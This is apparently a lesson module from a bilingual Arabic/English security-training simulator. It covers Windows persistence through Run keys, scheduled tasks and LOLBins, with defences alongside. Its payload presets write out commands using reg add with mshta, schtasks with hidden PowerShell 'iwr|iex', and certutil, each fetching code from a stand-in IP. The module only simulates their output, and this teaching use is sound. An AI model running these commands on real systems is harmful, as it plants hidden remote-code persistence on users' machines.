// المحطة 50 — الاستمرارية بأدوات النظام: يفضل شغّال بعد إعادة التشغيل.
// الفكرة: المهاجم ما بيحطش ملفًا مشبوهًا فقط؛ بيستخدم أدوات ويندوز نفسها (LOLBins)
// ومهام مجدولة ومفاتيح Run عشان يفضل شغّال. الدفاع: مراقبة هذه المواضع + أقل صلاحية.
SEC.define({
  num: 50, cat: 'malware', icon: SEC.ICON.malware,
  title: { ar: 'الاستمرارية: أدوات ويندوز نفسها بتحميك منه', en: 'Persistence: Windows\' own tools keep it alive' },
  subtitle: { ar: 'Run key ومهمة مجدولة وLOLBins', en: 'Run key, scheduled task, LOLBins' },
  card: {
    ar: 'مش محتاج ملفًا غريبًا: مفتاح Run بسيط، أو مهمة مجدولة تنفّذ PowerShell، أو أداة ويندوز موقّعة (mshta) بتحمّل نصًا من الإنترنت.',
    en: 'No odd file needed: a simple Run key, a scheduled task that runs PowerShell, or a signed Windows utility (mshta) that loads a script from the internet.'
  },
  fact: {
    ar: 'الاستمرارية بتستخدم مواضع موثوقة: <code>HKCU\\…\\Run</code>، مهمة مجدولة، خدمة، أو مجلد بدء التشغيل. و<b>LOLBins</b> أدوات موقّعة من مايكروسوفت (mshta، rundll32، regsvr32، certutil) بتعمل تنزيل وتنفيذ بدون ملف مشبوه. الكشف بيعتمد على مراقبة المواضع دي وعلى تسلسل الاستدعاء، مش على اسم الملف.',
    en: 'Persistence uses trusted locations: <code>HKCU\\…\\Run</code>, a scheduled task, a service, or the startup folder. <b>LOLBins</b> are Microsoft-signed utilities (mshta, rundll32, regsvr32, certutil) that download and execute without a suspicious file. Detection watches those locations and call sequences, not filenames.'
  },
  tryThis: {
    ar: 'شغّل الاستمرارية وشوفها بتشتغل بعد «إعادة التشغيل». بعدها فعّل الدفاع: المواضع دي مراقَبة، وأدوات LOLBins مقفولة للاستخدام المشروع فقط.',
    en: 'Run the persistence and watch it survive a "reboot". Then switch the defence on: those locations are monitored and LOLBin use is restricted to legitimate cases.'
  },
  takeaway: {
    ar: '<b>الخلاصة:</b> الاستمرارية بتختبئ في المواضع الموثوقة. <b>مراقبة Run/المهام/الخدمات</b>، و<b>تقييد LOLBins</b>، و<b>أقل صلاحية</b> بتمنع الكتابة في المواضع دي من الأساس.',
    en: '<b>Takeaway:</b> persistence hides in trusted places. <b>Monitor Run keys, tasks and services</b>, <b>restrict LOLBins</b>, and <b>least privilege</b> stops writes to those places in the first place.'
  },
  source: { label: 'MITRE ATT&CK T1547.001 — Registry Run Keys / Startup Folder', url: 'https://attack.mitre.org/techniques/T1547/001/' },
  mitre: 'T1547.001',
  target: {
    name: { ar: 'جهاز مستخدم — بعد إعادة التشغيل', en: 'A workstation — after reboot' },
    url: 'win://HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run',
    stack: { ar: 'Windows 11، بدون مراقبة لمواضع الاستمرارية', en: 'Windows 11 with no monitoring of persistence locations' },
    holds: { ar: 'بقاء الوصول بعد إغلاق الجلسة وإعادة التشغيل', en: 'access surviving logoff and reboot' }
  },
  control: {
    name: { ar: 'مراقبة مواضع الاستمرارية + تقييد LOLBins', en: 'Monitor persistence locations + restrict LOLBins' },
    layer: { ar: 'طبقة الجهاز', en: 'the endpoint layer' },
    how: {
      ar: 'Sysmon بيسجّل إنشاء المهام (EID 1 و11) والتعديل على مفاتيح Run، وقاعدة EDR بتمنع mshta/rundll32 من التحميل الشبكي، وسياسة التطبيقات بتمنع الكتابة في مجلد بدء التشغيل.',
      en: 'Sysmon records process creation and registry writes to Run keys, an EDR rule stops mshta and rundll32 from network fetches, and application policy blocks writes to the startup folder.'
    }
  },
  payload: {
    label: { ar: 'طريقة الاستمرارية', en: 'persistence method' },
    value: 'reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Updater /d "mshta http://203.0.113.44/u.hta"',
    presets: [
      { label: { ar: 'مفتاح Run + mshta', en: 'Run key + mshta' }, value: 'reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Updater /d "mshta http://203.0.113.44/u.hta"' },
      { label: { ar: 'مهمة مجدولة', en: 'scheduled task' }, value: 'schtasks /create /tn Updater /tr "powershell -w hidden -c iwr 203.0.113.44/a.ps1|iex" /sc onlogon' },
      { label: { ar: 'certutil تنزيل', en: 'certutil download' }, value: 'certutil -urlcache -f http://203.0.113.44/a.exe %TEMP%\\a.exe' }
    ]
  },
  metrics: [
    { key: 'survives', label: { ar: 'بعد إعادة التشغيل', en: 'after reboot' } },
    { key: 'lolbin', label: { ar: 'أداة نظام', en: 'LOLBin' } },
    { key: 'code', label: { ar: 'النتيجة', en: 'result' } }
  ],
  run: function (p) {
    var cmd = (p.payload || '').trim();
    var reg = /reg add/i.test(cmd), task = /schtasks/i.test(cmd), cert = /certutil/i.test(cmd);
    var lines = [], verdict, state = [], metrics;

    lines.push({ k: 'req', t: 'PS> ' + cmd });

    if (!p.defended) {
      if (reg) {
        lines.push({ k: 'log', t: 'registry  HKCU\\…\\Run\\Updater = mshta http://203.0.113.44/u.hta' });
        lines.push({ k: 'res', t: 'reboot → explorer.exe launches mshta → u.hta fetched and executed' });
        lines.push({ k: 'log', t: 'sysmon    EID 13 (registry set) written  ·  no rule matched' });
        verdict = { ok: true, text: { ar: 'الاستمرارية نجحت: بعد إعادة التشغيل رجع الاتصال.', en: 'Persistence worked: the connection returned after reboot.' } };
        state = [{ k: 'location', v: 'HKCU\\…\\Run\\Updater' }, { k: 'command', v: 'mshta http://203.0.113.44/u.hta' }, { k: 'survives_reboot', v: 'yes' }];
        metrics = { survives: '✔', lolbin: 'mshta', code: 'set' };
      } else if (task) {
        lines.push({ k: 'log', t: 'schtasks  task "Updater" created, trigger=onlogon, action=powershell -w hidden …' });
        lines.push({ k: 'res', t: 'logon → powershell runs → beacon to 203.0.113.44:443' });
        lines.push({ k: 'log', t: 'sysmon    EID 1 shows powershell with parent taskeng.exe  ·  no rule matched' });
        verdict = { ok: true, text: { ar: 'مهمة مجدولة بتشتغل عند كل دخول: استمرارية بدون ملف في بدء التشغيل.', en: 'A scheduled task runs at every logon: persistence with no startup file.' } };
        state = [{ k: 'task', v: 'Updater (onlogon)' }, { k: 'action', v: 'powershell hidden' }, { k: 'survives_reboot', v: 'yes' }];
        metrics = { survives: '✔', lolbin: 'schtasks', code: 'created' };
      } else if (cert) {
        lines.push({ k: 'log', t: 'certutil  -urlcache -f → %TEMP%\\a.exe (signed Microsoft binary doing the download)' });
        lines.push({ k: 'res', t: 'a.exe downloaded  ·  run by the user  ·  beacon to 203.0.113.44' });
        lines.push({ k: 'note', t: { ar: 'الأداة موقّعة من مايكروسوفت، فمفيش «ملف مشبوه» في السلسلة. ده اللي بيخلي LOLBins مفيدة للمهاجم.', en: 'The utility is Microsoft-signed, so there is no suspicious file in the chain. That is what makes LOLBins useful to an attacker.' } });
        verdict = { ok: true, text: { ar: 'تنزيل بأداة موثوقة: مفيش مؤشر على مستوى الملف.', en: 'A download by a trusted tool: no file-level indicator.' } };
        state = [{ k: 'lolbin', v: 'certutil' }, { k: 'downloaded', v: '%TEMP%\\a.exe' }];
        metrics = { survives: '—', lolbin: 'certutil', code: 'downloaded' };
      } else {
        lines.push({ k: 'res', t: 'command ran, no persistence location touched' });
        verdict = { ok: false, text: { ar: 'مفيش استمرارية في الأمر ده.', en: 'No persistence in this command.' } };
        state = [{ k: 'persistence', v: 'none' }];
        metrics = { survives: '—', lolbin: '—', code: 'ran' };
      }
    } else {
      lines.push({ k: 'log', t: 'sysmon  EID 13 registry set on \\Run\\ → rule 7402 alerts; value blocked' });
      lines.push({ k: 'res', t: 'registry write denied  ·  mshta network fetch blocked by policy' });
      lines.push({ k: 'log', t: 'applocker  startup folder and Run-key targets cannot execute unsigned content' });
      lines.push({ k: 'siem    rule 7403: scheduled task created with a hidden PowerShell action → alert + task removed' });
      lines.push({ k: 'note', t: { ar: 'المواضع دي مراقَبة، والأدوات دي مقيّدة، والقيمة اتقفلت. المحاولة نفسها بقت حدثًا في السجل.', en: 'Those locations are watched, those tools are restricted, and the value was blocked. The attempt itself is now a logged event.' } });
      verdict = { ok: false, text: { ar: 'الاستمرارية مرفوضة: الموضع مراقَب والأداة مقيّدة.', en: 'Persistence refused: the location is monitored and the tool is restricted.' } };
      state = [
        { k: 'run_key', v: 'write denied' },
        { k: 'scheduled_task', v: 'creation alerted and removed' },
        { k: 'lolbins', v: 'mshta/rundll32 network fetch blocked' },
        { k: 'survives_reboot', v: 'no' }
      ];
      metrics = { survives: '✘', lolbin: 'blocked', code: 'denied' };
    }
    return { lines: lines, verdict: verdict, state: state, metrics: metrics };
  }
});
